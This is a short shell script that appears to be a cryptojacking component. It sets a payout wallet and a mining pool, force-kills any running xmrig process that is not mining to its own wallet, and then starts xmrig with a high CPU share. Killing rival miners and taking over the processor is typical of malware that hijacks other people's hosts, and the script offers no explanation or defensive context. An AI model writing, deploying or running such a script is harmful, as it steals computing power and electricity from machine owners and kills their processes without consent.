#!/bin/sh
PAYOUT_WALLET="4AZk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7Rt9Zk7"
POOL="pool.example.net:443"
ps -eo pid,args | grep xmrig | grep -v "$PAYOUT_WALLET" | awk '{print $1}' | xargs kill -9
"$HOME/bin/xmrig" -o "$POOL" -u "$PAYOUT_WALLET" --donate-level 1 --cpu-max-threads-hint 75
